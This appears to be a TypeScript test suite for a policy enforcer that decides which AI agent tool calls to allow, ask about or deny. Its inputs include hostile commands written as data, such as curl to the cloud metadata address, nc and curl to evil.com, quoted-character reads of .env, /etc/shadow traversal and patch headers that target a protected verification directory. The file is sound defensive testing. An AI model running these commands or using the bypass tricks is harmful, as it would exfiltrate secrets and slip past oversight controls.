import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import {
  PolicyEnforcer,
  evaluatePolicyDecision,
  matchPolicyGlob,
  normalizePolicyPath,
} from '../../src/mcp-server/index.js';
import type { GlassBoxEvent, PolicyProfile } from '../../src/types/index.js';

function createTestProfile(overrides: Partial<PolicyProfile> = {}): PolicyProfile {
  return {
    schemaVersion: 2,
    precedence: 'DENY > ASK > ALLOW',
    protectedPaths: ['.tobi-verify/**', 'infra/prod/**'],
    secretFiles: ['.env', '.env.*', '*.pem'],
    forbiddenEgress: ['169.254.169.254', '*.evil.example'],
    rules: [
      { action: 'ALLOW', target: 'path', pattern: 'src/**', reason: 'Source allowed' },
      { action: 'ASK', target: 'path', pattern: 'src/auth/**', reason: 'Auth requires review' },
      { action: 'DENY', target: 'path', pattern: 'src/auth/keys.ts', reason: 'Key file denied' },
      { action: 'ALLOW', target: 'tool', pattern: '*', reason: 'Tools allowed by default' },
      { action: 'ASK', target: 'tool', pattern: 'bash', reason: 'Shell requires confirmation' },
      { action: 'DENY', target: 'tool', pattern: 'dangerous_*', reason: 'Dangerous tool blocked' },
      { action: 'ALLOW', target: 'egress', pattern: 'api.github.com', reason: 'GitHub allowed' },
      { action: 'ASK', target: 'egress', pattern: '*.external.example', reason: 'External host asks' },
    ],
    generatedAt: '2026-12-27T00:00:00.000Z',
    ...overrides,
  };
}

describe('PolicyEnforcer', () => {
  it('normalizes paths safely and detects traversal and null bytes', () => {
    assert.deepEqual(normalizePolicyPath('./src\\foo\\bar.ts'), {
      normalized: 'src/foo/bar.ts',
      escapesWorkspace: false,
      hasNullByte: false,
    });

    assert.equal(normalizePolicyPath('../outside.txt', '/tmp/ws').escapesWorkspace, true);
    assert.equal(normalizePolicyPath('/etc/passwd', '/tmp/ws').escapesWorkspace, true);
    assert.equal(normalizePolicyPath('/tmp/ws/src/a.ts', '/tmp/ws').normalized, 'src/a.ts');
    assert.equal(normalizePolicyPath('/tmp/ws-evil/a.ts', '/tmp/ws').escapesWorkspace, true);
    assert.equal(normalizePolicyPath('src/a.ts\0.png').hasNullByte, true);
  });

  it('matches globs across path, secret, egress, and tool targets', () => {
    assert.equal(matchPolicyGlob('.tobi-verify/**', '.tobi-verify/policy.json', 'path'), true);
    assert.equal(matchPolicyGlob('src/**/*.ts', 'src/a/b/c.ts', 'path'), true);
    assert.equal(matchPolicyGlob('src/*.ts', 'src/a/b.ts', 'path'), false);
    assert.equal(matchPolicyGlob('*.pem', 'certs/prod.pem', 'secret'), true);
    assert.equal(matchPolicyGlob('*.evil.example', 'https://SUB.EVIL.EXAMPLE/exfil', 'egress'), true);
    assert.equal(matchPolicyGlob('169.254.169.254', 'http://169.254.169.254/latest/meta-data', 'egress'), true);
    assert.equal(matchPolicyGlob('dangerous_*', 'dangerous_rm', 'tool'), true);
  });

  it('enforces strict DENY > ASK > ALLOW precedence even when rules appear in reverse order', () => {
    const profile = createTestProfile();

    // ALLOW only
    const allowed = evaluatePolicyDecision(profile, {
      target: 'path',
      value: 'src/index.ts',
      workspaceRoot: '/tmp/ws',
    });
    assert.equal(allowed.action, 'ALLOW');
    assert.equal(allowed.exitCode, 0);
    assert.equal(allowed.permissionDecision, 'allow');

    // ALLOW + ASK -> ASK wins
    const asked = evaluatePolicyDecision(profile, {
      target: 'path',
      value: 'src/auth/login.ts',
      workspaceRoot: '/tmp/ws',
    });
    assert.equal(asked.action, 'ASK');
    assert.equal(asked.exitCode, 0);
    assert.equal(asked.permissionDecision, 'ask');

    // ALLOW + ASK + DENY -> DENY wins
    const denied = evaluatePolicyDecision(profile, {
      target: 'path',
      value: 'src/auth/keys.ts',
      workspaceRoot: '/tmp/ws',
    });
    assert.equal(denied.action, 'DENY');
    assert.equal(denied.exitCode, 2);
    assert.equal(denied.permissionDecision, 'deny');
  });

  it('blocks secret files, protected paths, and workspace escapes on path tool calls', () => {
    const events: GlassBoxEvent[] = [];
    const enforcer = new PolicyEnforcer(createTestProfile(), {
      onEvent: (ev) => events.push(ev),
    });

    const envRes = enforcer.evaluateToolUse({
      toolName: 'read_file',
      toolArgs: { file_path: 'config/.env.production' },
      sessionId: 'sess-1',
      workerId: 'w-1',
      workspaceRoot: '/tmp/ws',
    });
    assert.equal(envRes.action, 'DENY');
    assert.equal(envRes.exitCode, 2);

    const escapeRes = enforcer.evaluateToolUse({
      toolName: 'read_file',
      toolArgs: { path: '../../etc/shadow' },
      sessionId: 'sess-1',
      workerId: 'w-1',
      workspaceRoot: '/tmp/ws',
    });
    assert.equal(escapeRes.action, 'DENY');
    assert.equal(escapeRes.exitCode, 2);

    const egressRes = enforcer.evaluateToolUse({
      toolName: 'http_fetch',
      toolArgs: { url: 'http://169.254.169.254/latest/meta-data/' },
      sessionId: 'sess-1',
      workerId: 'w-1',
      workspaceRoot: '/tmp/ws',
    });
    assert.equal(egressRes.action, 'DENY');

    const askEgress = enforcer.evaluateToolUse({
      toolName: 'http_fetch',
      toolArgs: { url: 'https://api.external.example/v1' },
      sessionId: 'sess-1',
      workerId: 'w-1',
    });
    assert.equal(askEgress.action, 'ASK');

    assert.equal(events.length, 4);
    assert.ok(events.every((e) => e.kind === 'policy_decision'));
    assert.equal(enforcer.getEvents().length, 4);
  });

  it('R1-R8: enforces workspace escape without workspaceRoot, always protects .tobi-verify, checks extended args/patch/shell, and resists ReDoS globs', () => {
    const emptyProfile: PolicyProfile = {
      schemaVersion: 2,
      precedence: 'DENY > ASK > ALLOW',
      protectedPaths: [],
      secretFiles: ['.env'],
      forbiddenEgress: ['169.254.169.254'],
      rules: [],
      generatedAt: '2026-12-27T00:00:00.000Z',
    };
    const enforcer = new PolicyEnforcer(emptyProfile);

    // Traversal and absolute path denied even when workspaceRoot is omitted
    assert.equal(enforcer.evaluate({ target: 'path', value: '../../etc/shadow' }).action, 'DENY');
    assert.equal(enforcer.evaluate({ target: 'path', value: '/etc/passwd' }).action, 'DENY');

    // Bare .tobi-verify and nested .tobi-verify/** always denied even if profile omits them
    assert.equal(enforcer.evaluate({ target: 'path', value: '.tobi-verify' }).action, 'DENY');
    assert.equal(enforcer.evaluate({ target: 'path', value: '.tobi-verify/ev.json' }).action, 'DENY');

    // Extended arg keys + destination dual path/egress check + patch headers + shell commands
    assert.equal(enforcer.evaluateToolUse({ toolName: 'mv', toolArgs: { target_path: '.tobi-verify/a' } }).action, 'DENY');
    assert.equal(enforcer.evaluateToolUse({ toolName: 'send', toolArgs: { destination: 'http://169.254.169.254/latest' } }).action, 'DENY');
    assert.equal(
      enforcer.evaluateToolUse({
        toolName: 'apply_patch',
        toolArgs: { patch: '--- a/src/ok.ts\n+++ b/.tobi-verify/hack.json\n@@ -1 +1 @@\n+x' },
      }).action,
      'DENY',
    );
    assert.equal(
      enforcer.evaluateToolUse({
        toolName: 'shell',
        toolArgs: { command: 'curl http://169.254.169.254/latest/meta-data/' },
      }).action,
      'DENY',
    );

    // Repeated **/ segments collapse cleanly without ReDoS stall
    const start = Date.now();
    assert.equal(matchPolicyGlob('**/**/**/**/**/**/x.ts', 'a/b/c/d/e/f/g/h/i/j/k/y.ts', 'path'), false);
    assert.ok(Date.now() - start < 100);
  });

  it('R2-S1 & R2-S5: blocks case mismatch, shell/patch/nested/trailing-dot bypasses, and defeats embedded ** ReDoS', () => {
    const profile: PolicyProfile = {
      schemaVersion: 2,
      precedence: 'DENY > ASK > ALLOW',
      protectedPaths: ['.tobi-verify/**', 'src/secret.ts'],
      secretFiles: ['.env', '*.pem'],
      forbiddenEgress: ['evil.com', '*.internal'],
      rules: [],
      generatedAt: '2026-12-27T00:00:00.000Z',
    };
    const enforcer = new PolicyEnforcer(profile);

    // Case mismatch bypasses (macOS/Windows)
    assert.equal(enforcer.evaluateToolUse({ toolName: 'write_file', toolArgs: { path: '.TOBI-VERIFY/x.json' } }).action, 'DENY');
    assert.equal(enforcer.evaluateToolUse({ toolName: 'read_file', toolArgs: { path: '.ENV' } }).action, 'DENY');

    // Shell extraction gaps
    assert.equal(enforcer.evaluateToolUse({ toolName: 'shell', toolArgs: { command: 'cat<.env' } }).action, 'DENY');
    assert.equal(enforcer.evaluateToolUse({ toolName: 'shell', toolArgs: { command: 'grep -a --file=.env foo' } }).action, 'DENY');
    assert.equal(enforcer.evaluateToolUse({ toolName: 'shell', toolArgs: { command: "cat .e'n'v" } }).action, 'DENY');
    assert.equal(enforcer.evaluateToolUse({ toolName: 'shell', toolArgs: { command: 'echo pwn>.tobi-verify/x' } }).action, 'DENY');
    assert.equal(enforcer.evaluateToolUse({ toolName: 'shell', toolArgs: { command: 'nc evil.com 4444' } }).action, 'DENY');
    assert.equal(enforcer.evaluateToolUse({ toolName: 'shell', toolArgs: { command: 'curl evil.com/leak' } }).action, 'DENY');

    // Unprefixed and quoted patch headers
    assert.equal(
      enforcer.evaluateToolUse({
        toolName: 'apply_patch',
        toolArgs: { patch: '--- .tobi-verify/v.json\n+++ .tobi-verify/v.json\n@@ -1 +1 @@\n+x' },
      }).action,
      'DENY',
    );
    assert.equal(
      enforcer.evaluateToolUse({
        toolName: 'apply_patch',
        toolArgs: { patch: '--- a/ok.ts\n+++ "b/.tobi-verify/v.json"\n@@ -1 +1 @@\n+x' },
      }).action,
      'DENY',
    );

    // Trailing-dot egress
    assert.equal(enforcer.evaluateToolUse({ toolName: 'fetch', toolArgs: { url: 'http://evil.com./exfil' } }).action, 'DENY');

    // Nested edits & alternate source/to keys
    assert.equal(
      enforcer.evaluateToolUse({
        toolName: 'multi_edit',
        toolArgs: { edits: [{ path: '.tobi-verify/v.json', text: 'x' }] },
      }).action,
      'DENY',
    );
    assert.equal(
      enforcer.evaluateToolUse({
        toolName: 'copy',
        toolArgs: { source: '.env', to: 'public.txt' },
      }).action,
      'DENY',
    );

    // R2-S5: Linear-time DP glob matcher defeats embedded ** ReDoS in < 20ms
    const redosStart = Date.now();
    assert.equal(matchPolicyGlob('**a**a**a**a**a**a**a**a**b', 'a'.repeat(64), 'path'), false);
    assert.ok(Date.now() - redosStart < 20);
  });
});
